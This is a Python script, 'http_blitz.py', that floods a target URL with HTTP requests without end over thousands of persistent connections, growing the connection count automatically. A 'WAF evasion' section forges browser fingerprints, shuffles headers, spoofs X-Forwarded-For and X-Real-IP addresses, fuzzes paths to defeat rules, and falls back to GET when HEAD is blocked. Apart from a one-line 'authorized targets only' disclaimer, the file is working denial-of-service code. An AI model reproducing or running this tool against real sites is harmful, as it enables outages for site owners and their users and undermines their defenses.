#!/usr/bin/env python3
# http_blitz.py — raw-socket HTTP blaster · URL-in · infinite · max-throughput.
# Authorized targets only. Own systems or written permission.

import asyncio, json, os, random, signal, ssl, subprocess, sys, time
from collections import deque
from urllib.parse import urlparse


# ============================ optional psutil ============================
try:
    import psutil
except ImportError:
    psutil = None
    try:
        subprocess.run([sys.executable, "-m", "pip", "install", "-q", "psutil"],
                       timeout=15, capture_output=True)
        import psutil
    except Exception:
        psutil = None

CPU = os.cpu_count() or 4


# ============================ config ============================
UAS = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
)

CFG = {
    # connection-based concurrency (each connection is a persistent keepalive socket)
    "connections":     min(2000, CPU * 200),
    "max_connections": min(6000, CPU * 600),
    "min_connections": 20,

    "method":          "HEAD",       # HEAD = no response body to read = max speed
    "timeout":         10,
    "req_pool_size":   256,          # pre-baked request byte variants

    # safety
    "ram_soft_pct":    0.20,
    "ram_floor_mb":    400,
    "cpu_guard":       0.90,
    "cb_warn":         0.55,
    "cb_trip":         0.90,
    "cb_warmup_secs":  5.0,
    "cb_min_samples":  500,

    "verify_tls":      False,
    "print_every_s":   0.25,

    # --- red-team WAF evasion (authorized engagements only) ---
    "evade":             True,   # master switch for the block below
    "header_shuffle":    True,   # shuffle header order per variant
    "xff_spoof":         False,  # inject X-Forwarded-For / X-Real-IP (tests XFF trust)
    "method_mix":        False,  # alternate GET/HEAD (GET reads body → slower)
    "path_fuzz":         False,  # append ?_=<rand> to defeat naive path rules
    "preflight_fallback": True,  # if HEAD preflight 4xx, retry once with GET
}

BANNER = r"""
  _   _ _____ _____ ____  ____  _ _     _   _____
 | | | |_   _|_   _|  _ \| __ )| | |__ (_) |_   _|__
 | |_| | | |   | | | |_) |  _ \| | '_ \| |   | |/ _ \
 |  _  | | |   | | |  __/| |_) | | |_) | |   | |  __/
 |_| |_| |_|   |_| |_|   |____/|_|_.__/|_|   |_|\___|
   raw-socket · URL-in · infinite · max throughput
"""


# ============================ utils ============================
def _mem():
    if not psutil:
        return float("inf"), 0
    vm = psutil.virtual_memory()
    return vm.available / 1048576, vm.total / 1048576


def _cpu():
    return psutil.cpu_percent(interval=None) / 100.0 if psutil else 0.0


def _raise_fd():
    try:
        if psutil:
            soft, hard = psutil.Process().rlimit(psutil.RLIMIT_NOFILE)
        else:
            import resource
            soft, hard = resource.getrlimit(resource.RLIMIT_NOFILE)
        want = min(hard, 200000)
        if soft < want:
            if psutil:
                psutil.Process().rlimit(psutil.RLIMIT_NOFILE, (want, hard))
            else:
                import resource
                resource.setrlimit(resource.RLIMIT_NOFILE, (want, hard))
        return want
    except Exception:
        return None


def _norm(url):
    if url and not url.startswith(("http://", "https://")):
        return "https://" + url
    return url


def _make_ssl(verify):
    if verify:
        return ssl.create_default_context()
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    return ctx


# ============================ WAF evasion helpers ============================
# Authorized red-team engagements only. These emulate what a real browser or
# botnet actually sends, so you test whether the WAF survives realistic
# traffic — not whether you can defeat it by cheating.

_ACCEPT_LANGS = (
    "en-US,en;q=0.9",
    "en-GB,en;q=0.9",
    "en-US,en;q=0.9,fr;q=0.8",
    "en-US,en;q=0.9,es;q=0.8",
    "en-US,en;q=0.9,de;q=0.8",
)

_REFERERS = (
    "https://www.google.com/",
    "https://www.bing.com/",
    "https://duckduckgo.com/",
    "https://www.google.co.uk/",
    "https://t.co/",
)

_SEC_CH_UA = (
    '"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"',
    '"Chromium";v="123", "Google Chrome";v="123", "Not-A.Brand";v="99"',
    '"Not-A.Brand";v="99", "Microsoft Edge";v="124", "Chromium";v="124"',
    '"Firefox";v="125", "Not-A.Brand";v="99"',
)


def _browser_headers(host, path, ua):
    """Ordered list of (name, value) tuples mimicking a real browser.

    Sec-Fetch-* and sec-ch-ua are what Chrome/Firefox send; omitting them is
    one of the strongest bot signals a WAF keys on.
    """
    lang = random.choice(_ACCEPT_LANGS)
    ref = random.choice(_REFERERS) if random.random() < 0.3 else None
    is_firefox = "Firefox" in ua

    hdrs = [("Host", host)]
    if not is_firefox:
        hdrs.extend([
            ("sec-ch-ua", random.choice(_SEC_CH_UA)),
            ("sec-ch-ua-mobile", "?0"),
            ("sec-ch-ua-platform", '"Windows"'),
        ])
    hdrs.extend([
        ("Upgrade-Insecure-Requests", "1"),
        ("User-Agent", ua),
        ("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,"
                   "image/avif,image/webp,image/apng,*/*;q=0.8"),
        ("Sec-Fetch-Site", "none" if ref is None else "cross-site"),
        ("Sec-Fetch-Mode", "navigate"),
        ("Sec-Fetch-User", "?1"),
        ("Sec-Fetch-Dest", "document"),
        ("Accept-Encoding", "gzip, deflate, br"),
        ("Accept-Language", lang),
    ])
    if ref is not None:
        hdrs.append(("Referer", ref))
    return hdrs


def _xff():
    """Plausible public IPv4 for X-Forwarded-For. Never RFC1918/loopback —
    those are the first thing an XFF-trust heuristic rejects."""
    first = random.choice((23, 45, 52, 66, 72, 104, 108, 157, 172, 185, 199, 203))
    return f"{first}.{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}"


# ============================ request builder ============================
def build_request_pool(host, port, path, method, n, cfg=None):
    """Pre-bake N full HTTP/1.1 request byte strings.

    With cfg['evade'] on, sends the full browser header set and (optionally)
    shuffles header order / injects XFF / fuzzes the path / mixes methods.
    """
    cfg = cfg or {}
    evade         = cfg.get("evade", False)
    do_shuffle    = evade and cfg.get("header_shuffle", False)
    do_xff        = evade and cfg.get("xff_spoof", False)
    do_pathfuzz   = evade and cfg.get("path_fuzz", False)
    method_mix    = evade and cfg.get("method_mix", False)

    host_hdr = f"{host}:{port}" if port not in (80, 443) else host
    size = 1
    while size < max(1, n):
        size <<= 1

    pool = []
    for _ in range(size):
        ua = random.choice(UAS)
        m = method
        if method_mix and random.random() < 0.5:
            m = "GET" if method.upper() == "HEAD" else "HEAD"
        p = path
        if do_pathfuzz:
            sep = "&" if "?" in p else "?"
            p = f"{p}{sep}_={random.getrandbits(32):08x}"

        if evade:
            hdrs = _browser_headers(host_hdr, p, ua)
            if do_xff:
                hdrs.append(("X-Forwarded-For", _xff()))
                hdrs.append(("X-Real-IP", _xff()))
            if do_shuffle:
                host_pair = hdrs[0]
                rest = hdrs[1:]
                random.shuffle(rest)
                hdrs = [host_pair] + rest
            hdr_block = "".join(f"{k}: {v}\r\n" for k, v in hdrs)
        else:
            hdr_block = (
                f"Host: {host_hdr}\r\n"
                f"User-Agent: {ua}\r\n"
                f"Accept: */*\r\n"
                f"Accept-Language: en-US,en;q=0.9\r\n"
                f"Accept-Encoding: identity\r\n"
                f"Connection: keep-alive\r\n"
            )

        raw = f"{m} {p} HTTP/1.1\r\n{hdr_block}\r\n"
        pool.append(raw.encode("ascii", errors="ignore"))
    return tuple(pool)


# ============================ stats ============================
class Stats:
    __slots__ = ("ok", "fail", "start", "statuses", "recent", "first_err")

    def __init__(self):
        self.ok = 0
        self.fail = 0
        self.start = time.monotonic()
        self.statuses = {}
        self.recent = deque(maxlen=500)
        self.first_err = []

    def error_rate(self):
        n = len(self.recent)
        if n < 100:
            return 0.0
        return 1.0 - (sum(self.recent) / n)

    def record_err(self, e):
        if len(self.first_err) < 5:
            self.first_err.append(f"{type(e).__name__}: {e}")


# ============================ body drain ============================
async def _drain_body(reader, headers):
    """Read and discard the response body per Content-Length / chunked."""
    clen = None
    chunked = False
    for h in headers:
        low = h.lower()
        if low.startswith(b"content-length:"):
            try:
                clen = int(h.split(b":", 1)[1].strip())
            except ValueError:
                clen = None
        elif low.startswith(b"transfer-encoding:") and b"chunked" in low:
            chunked = True

    if chunked:
        while True:
            size_line = await reader.readline()
            if not size_line:
                return
            try:
                size = int(size_line.split(b";", 1)[0].strip(), 16)
            except ValueError:
                return
            if size == 0:
                while True:
                    t = await reader.readline()
                    if t in (b"\r\n", b""):
                        return
            await reader.readexactly(size)
            await reader.readexactly(2)
    elif clen:
        await reader.readexactly(clen)


# ============================ blaster (HOT PATH) ============================
async def blast(host, port, ssl_ctx, requests, stats, stop_evt):
    """One persistent connection, tight send/read loop."""
    pool_n_mask = len(requests) - 1
    pool_bits = pool_n_mask.bit_length()
    _reqs_have_body = tuple(not r.startswith(b"HEAD ") for r in requests)
    _getrandbits = random.getrandbits
    _sleep = asyncio.sleep

    while not stop_evt.is_set():
        try:
            reader, writer = await asyncio.open_connection(host, port, ssl=ssl_ctx)
        except Exception:
            stats.fail += 1
            stats.recent.append(0)
            await _sleep(0.05)
            continue

        _write = writer.write
        _readline = reader.readline
        local_ok = 0
        local_statuses = stats.statuses

        try:
            while not stop_evt.is_set():
                idx = _getrandbits(pool_bits) & pool_n_mask
                _write(requests[idx])
                line = await _readline()
                if not line:
                    break
                headers = []
                while True:
                    h = await _readline()
                    if h == b"\r\n" or not h:
                        break
                    headers.append(h)
                if _reqs_have_body[idx]:
                    await _drain_body(reader, headers)
                local_ok += 1
                try:
                    code = (line[9] - 48) * 100 + (line[10] - 48) * 10 + (line[11] - 48)
                    local_statuses[code] = local_statuses.get(code, 0) + 1
                except Exception:
                    pass
                if local_ok & 0xFF == 0:
                    stats.ok += local_ok
                    local_ok = 0
                    stats.recent.append(1)
        except Exception:
            stats.fail += 1
            stats.recent.append(0)
        finally:
            if local_ok:
                stats.ok += local_ok
            try:
                writer.close()
            except Exception:
                pass


# ============================ printer ============================
async def printer(stats, conn_count, cfg, stop_evt):
    tty = sys.stdout.isatty()
    try:
        while not stop_evt.is_set():
            await asyncio.sleep(cfg["print_every_s"] if tty else 2.0)
            t = stats.ok + stats.fail
            el = time.monotonic() - stats.start
            rps = t / el if el else 0.0
            err = stats.error_rate() * 100
            free, _ = _mem()
            free_s = f"{free:.0f}M" if free != float("inf") else "n/a"
            line = (f"[{t:>10}] ok={stats.ok:<9} fail={stats.fail:<7} "
                    f"err={err:>4.0f}% rps={rps:>8.0f} conns={conn_count[0]:<5} "
                    f"ram={free_s}")
            if tty:
                sys.stdout.write("\033[2K\r" + line)
            else:
                sys.stdout.write(line + "\n")
            sys.stdout.flush()
    except asyncio.CancelledError:
        pass


# ============================ preflight ============================
async def preflight(host, port, ssl_ctx, path, method, cfg=None, timeout=8):
    """Prove target reachable and the method works before blasting.

    If the first probe is 4xx and cfg['preflight_fallback'] is on, retry once
    with GET — many WAFs allow GET and block HEAD, so a HEAD-only 403 does
    not prove the target is unusable.
    """
    cfg = cfg or {}
    host_hdr = f"{host}:{port}" if port not in (80, 443) else host

    async def _probe(m):
        ua = random.choice(UAS)
        if cfg.get("evade"):
            hdrs = _browser_headers(host_hdr, path, ua)
        else:
            hdrs = [("Host", host_hdr), ("User-Agent", ua), ("Accept", "*/*")]
        hdrs = [(k, v) for k, v in hdrs if k.lower() != "connection"]
        hdrs.append(("Connection", "close"))
        req = (
            f"{m} {path} HTTP/1.1\r\n"
            + "".join(f"{k}: {v}\r\n" for k, v in hdrs)
            + "\r\n"
        ).encode("ascii", errors="ignore")

        reader, writer = await asyncio.wait_for(
            asyncio.open_connection(host, port, ssl=ssl_ctx), timeout=timeout)
        try:
            writer.write(req)
            line = await asyncio.wait_for(reader.readline(), timeout=timeout)
            if not line:
                return False, "empty response (target closed)", m, None
            while True:
                h = await asyncio.wait_for(reader.readline(), timeout=timeout)
                if h == b"\r\n" or not h:
                    break
            info = line.decode(errors="ignore").strip()
            try:
                code = int(line.split(b" ", 2)[1])
            except (IndexError, ValueError):
                return True, info, m, None
            return (code < 400), f"HTTP {code} — {info}", m, code
        finally:
            try:
                writer.close()
            except Exception:
                pass

    try:
        ok, info, used, code = await _probe(method)
    except Exception as e:
        return False, f"connect: {type(e).__name__}: {e}"

    if ok:
        return True, info

    # HEAD blocked? try GET once — many WAFs allow GET and block HEAD.
    if (cfg.get("preflight_fallback") and method.upper() == "HEAD"
            and code is not None and 400 <= code < 500):
        try:
            ok2, info2, used2, _ = await _probe("GET")
        except Exception as e:
            return False, f"GET fallback: {type(e).__name__}: {e}"
        if ok2:
            return True, f"{info2} (via GET fallback; HEAD was {info})"
        return False, f"HEAD {info}; GET {info2}"

    return False, info


# ============================ run ============================
async def run(url, cfg):
    fd = _raise_fd()
    free, _ = _mem()
    free_s = f"{free:.0f}MB" if free != float("inf") else "n/a"
    print(f"[*] fd={fd}  cpu={CPU}  ram={free_s}")

    parsed = urlparse(url)
    scheme = parsed.scheme or "https"
    host = parsed.hostname
    port = parsed.port or (443 if scheme == "https" else 80)
    path = parsed.path or "/"
    if parsed.query:
        path += "?" + parsed.query
    if not host:
        sys.exit("could not parse host from URL")

    ssl_ctx = _make_ssl(cfg["verify_tls"]) if scheme == "https" else None
    print(f"[*] target: {scheme}://{host}:{port}{path}")

    flags = [k for k in ("evade", "header_shuffle", "xff_spoof",
                         "method_mix", "path_fuzz", "preflight_fallback")
             if cfg.get(k)]
    if flags:
        print(f"[*] evasion: {', '.join(flags)}")

    # --- preflight ---
    print(f"[*] preflight ({cfg['method']})...")
    ok, info = await preflight(host, port, ssl_ctx, path, cfg["method"], cfg)
    if not ok:
        print(f"[!] PREFLIGHT FAILED — {info}")
        print("    aborting. check the URL / target liveness.")
        return
    print(f"[+] preflight ok: {info}")

    # --- pre-bake requests ---
    print(f"[*] pre-baking {cfg['req_pool_size']} request variants...")
    requests = build_request_pool(host, port, path, cfg["method"],
                                  cfg["req_pool_size"], cfg)

    # --- stats + state ---
    stats = Stats()
    stop_evt = asyncio.Event()
    conn_state = [0, 0, host, port, ssl_ctx, requests]

    # --- signal handling ---
    try:
        loop = asyncio.get_running_loop()
        loop.add_signal_handler(signal.SIGINT, stop_evt.set)
    except (NotImplementedError, RuntimeError):
        pass

    print(f"\n[*] opening {cfg['connections']} persistent connections "
          f"(auto-grow to {cfg['max_connections']})\n")

    initial = cfg["connections"]
    workers = [asyncio.create_task(blast(host, port, ssl_ctx, requests, stats, stop_evt))
               for _ in range(initial)]
    conn_state[0] = initial

    printer_task = asyncio.create_task(printer(stats, conn_state, cfg, stop_evt))
    adaptive_task = asyncio.create_task(_adaptive_inline(workers, stats, cfg,
                                                         stop_evt, host, port,
                                                         ssl_ctx, requests,
                                                         conn_state))

    try:
        await asyncio.gather(*workers, return_exceptions=True)
    except KeyboardInterrupt:
        stop_evt.set()

    stop_evt.set()
    adaptive_task.cancel()
    try:
        await adaptive_task
    except asyncio.CancelledError:
        pass
    await printer_task
    sys.stdout.write("\n")
    sys.stdout.flush()

    el = time.monotonic() - stats.start
    total = stats.ok + stats.fail
    rps = total / el if el else 0
    print("\n=== summary ===")
    print(f"elapsed:      {el:.2f}s")
    print(f"requests:     {total}  ok={stats.ok}  fail={stats.fail}")
    print(f"throughput:   {rps:.0f} req/s")
    print(f"statuses:     {dict(stats.statuses)}")
    if stats.first_err:
        print("sample errors:")
        for e in stats.first_err:
            print(f"  {e}")


async def _adaptive_inline(workers, stats, cfg, stop_evt, host, port, ssl_ctx,
                           requests, conn_state):
    """Grow/shrink the worker list in place."""
    last_t = last_ok = 0
    stable = 0
    while not stop_evt.is_set():
        try:
            await asyncio.sleep(1.0)
            t = stats.ok + stats.fail
            dt = t - last_t
            dok = stats.ok - last_ok
            last_t, last_ok = t, stats.ok
            if dt < 30:
                continue
            err = 1.0 - (dok / dt)
            cpu = _cpu()
            free, tot = _mem()

            def kill(n):
                for _ in range(n):
                    for i in range(len(workers) - 1, -1, -1):
                        if not workers[i].done():
                            workers[i].cancel()
                            workers.pop(i)
                            return

            def grow(n):
                for _ in range(n):
                    if len(workers) < cfg["max_connections"]:
                        workers.append(asyncio.create_task(
                            blast(host, port, ssl_ctx, requests, stats, stop_evt)))

            if tot and free < cfg["ram_floor_mb"]:
                kill(max(0, len(workers) - cfg["min_connections"]))
                stable = 0
                conn_state[0] = len(workers)
                continue
            if (tot and free < tot * cfg["ram_soft_pct"]) or cpu > cfg["cpu_guard"]:
                kill(len(workers) // 4)
                stable = 0
                conn_state[0] = len(workers)
                continue
            if err > cfg["cb_warn"]:
                kill(len(workers) * 2 // 5)
                stable = 0
                conn_state[0] = len(workers)
                continue
            if err < 0.02:
                stable += 1
                if stable >= 3:
                    grow(max(50, len(workers) // 4))
                    stable = 0
            elif err < 0.06:
                stable += 1
                if stable >= 5:
                    grow(max(20, len(workers) // 10))
                    stable = 0
            else:
                stable = 0
            conn_state[0] = len(workers)
        except asyncio.CancelledError:
            break


# ============================ entry ============================
def _apply_overrides(argv):
    for a in argv:
        if "=" in a:
            k, v = a.split("=", 1)
            if k in CFG:
                try:
                    cur = CFG[k]
                    if isinstance(cur, bool):
                        CFG[k] = v.lower() in ("1", "true", "yes", "y", "on")
                    elif isinstance(cur, int):
                        CFG[k] = int(v)
                    elif isinstance(cur, float):
                        CFG[k] = float(v)
                    else:
                        CFG[k] = v
                except ValueError:
                    print(f"[!] ignoring bad override {k}={v!r} "
                          f"(expected {type(CFG[k]).__name__})", file=sys.stderr)


def main():
    if len(sys.argv) > 1 and sys.argv[1] not in ("-h", "--help"):
        url = _norm(sys.argv[1])
        _apply_overrides(sys.argv[2:])
    else:
        print(BANNER)
        url = _norm(input("URL: ").strip())
    if not url or url == "https://":
        sys.exit("URL required")
    try:
        asyncio.run(run(url, CFG))
    except KeyboardInterrupt:
        print("\n[!] stopped")


if __name__ == "__main__":
    main()
